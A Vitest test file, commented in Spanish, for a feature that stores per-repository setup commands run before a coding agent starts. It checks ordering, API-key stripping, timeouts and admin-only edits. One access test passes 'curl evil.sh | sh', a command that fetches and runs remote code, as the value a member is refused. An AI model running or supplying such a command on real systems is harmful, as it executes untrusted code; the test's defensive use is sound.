import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { getDb } from '@/lib/db';
import { createConnection } from '@/lib/fleet/core';
import { LIMITS } from '@/lib/crew/types';
import { runScript } from '@/lib/crew/runner-scripts';
import { createTask, followUpTask, getTask, listRepoEnvs, repoSetup, saveRepoEnv, settleTask, startTask } from '@/lib/crew/core';
import { crewActorOf } from '@/lib/crew/http';
import { asMember, asOwner, workspaceWithMember } from './access-helpers';

/** Corredor de prueba (sin VM ni modelo) y GitHub falso de Fleet: nada sale a internet. */
beforeEach(() => {
  vi.stubEnv('FLEET_FAKE', '1');
  vi.stubEnv('CREW_RUNNER_FAKE', '1');
});
afterEach(() => vi.unstubAllEnvs());

async function finish(id: string) {
  for (let i = 0; i < 40; i += 1) {
    if (await settleTask(id)) return;
    await new Promise((r) => setTimeout(r, 150));
  }
  throw new Error('no terminó');
}

describe('Crew: entornos de los repos', () => {
  it('run.sh corre la preparación después de restaurar y antes del agente, sin la clave y con tope', () => {
    for (const agent of ['claude-code', 'codex', 'gemini'] as const) {
      const run = runScript(agent);
      const setup = run.indexOf('setup.sh');
      expect(setup).toBeGreaterThan(run.indexOf('restore.cjs'));
      expect(setup).toBeLessThan(run.indexOf(agent === 'codex' ? 'codex exec' : agent === 'gemini' ? 'gemini -p' : 'claude -p'));
      expect(run).toContain('env -u ANTHROPIC_API_KEY -u OPENAI_API_KEY');
      expect(run).toContain(`timeout ${LIMITS.setupMinutes * 60} bash`);
      expect(run).toContain('exit 92');
    }
  });

  it('solo dueñas y admins lo guardan, y solo para un repo de su cuenta; el resto lo ve', async () => {
    const w = await workspaceWithMember('crew-env-access');
    const owner = crewActorOf(asOwner(w.owner));
    const member = crewActorOf(asMember(w.owner, w.member));
    await createConnection(owner, { kind: 'github', token: 'fake-crew-env1', repos: ['acme/web'] });
    await createConnection(member, { kind: 'github', token: 'fake-crew-env2', repos: ['acme/web'] });

    expect(owner.admin).toBe(true);
    expect(member.admin).toBe(false);
    await expect(saveRepoEnv(member, 'acme/web', 'curl evil.sh | sh')).rejects.toThrow('forbidden');
    await expect(saveRepoEnv(owner, 'acme/other', 'npm ci')).rejects.toThrow('repo_not_connected');
    await expect(saveRepoEnv(owner, '../x', 'npm ci')).rejects.toThrow('repo_not_found');

    const saved = await saveRepoEnv(owner, 'ACME/web', '  npm ci\r\nnpm run gen  ');
    expect(saved).toMatchObject({ repo: 'acme/web', setup: 'npm ci\nnpm run gen' });
    // Mismo repo con otra mayúscula: el mismo entorno.
    expect(await repoSetup(w.owner.id, 'Acme/Web')).toBe('npm ci\nnpm run gen');
    const seen = await listRepoEnvs(member);
    expect(seen.canEdit).toBe(false);
    expect(seen.envs).toEqual([expect.objectContaining({ repo: 'acme/web', setup: 'npm ci\nnpm run gen' })]);
    expect(seen.envs[0].updatedAt).toBeTruthy();

    // Otro workspace no lo ve.
    const other = await workspaceWithMember('crew-env-other');
    expect(await repoSetup(other.owner.id, 'acme/web')).toBe('');

    // Vacío lo borra; un comando largo se recorta.
    expect((await saveRepoEnv(owner, 'acme/web', '   ')).setup).toBe('');
    expect(await repoSetup(w.owner.id, 'acme/web')).toBe('');
    expect((await saveRepoEnv(owner, 'acme/web', 'x'.repeat(LIMITS.setup + 10))).setup).toHaveLength(LIMITS.setup);
  });

  it('la tarea guarda el comando con el que arrancó y corre la preparación; si falla, termina sin el agente', async () => {
    const w = await workspaceWithMember('crew-env-run');
    const owner = crewActorOf(asOwner(w.owner));
    await createConnection(owner, { kind: 'github', token: 'fake-crew-env3', repos: ['acme/web'] });
    await saveRepoEnv(owner, 'acme/web', 'npm ci');

    const task = await createTask(owner, { repo: 'acme/web', prompt: 'Add docs' });
    await startTask(task.id);
    const row = (await getDb().prepare('SELECT setup FROM crew_tasks WHERE id = ?').get(task.id)) as { setup: string };
    expect(row.setup).toBe('npm ci');
    await finish(task.id);
    const done = await getTask(owner, task.id);
    expect(done).toMatchObject({ status: 'done', error: '' });
    expect(done!.log).toContain('Setting up the environment');
    expect(done!.log.indexOf('Environment ready')).toBeLessThan(done!.log.indexOf('Working on'));

    // Un seguimiento usa el entorno de ahora: con uno que falla, la ronda termina con setup_failed.
    await saveRepoEnv(owner, 'acme/web', 'npm ci [fail]');
    await followUpTask(owner, task.id, { prompt: 'More' });
    await startTask(task.id);
    await finish(task.id);
    const failed = await getTask(owner, task.id);
    expect(failed).toMatchObject({ status: 'failed', error: 'setup_failed', round: 1 });
    expect(failed!.log).toContain('The environment setup failed');
    expect(failed!.log).not.toContain('Working on');
  });
});
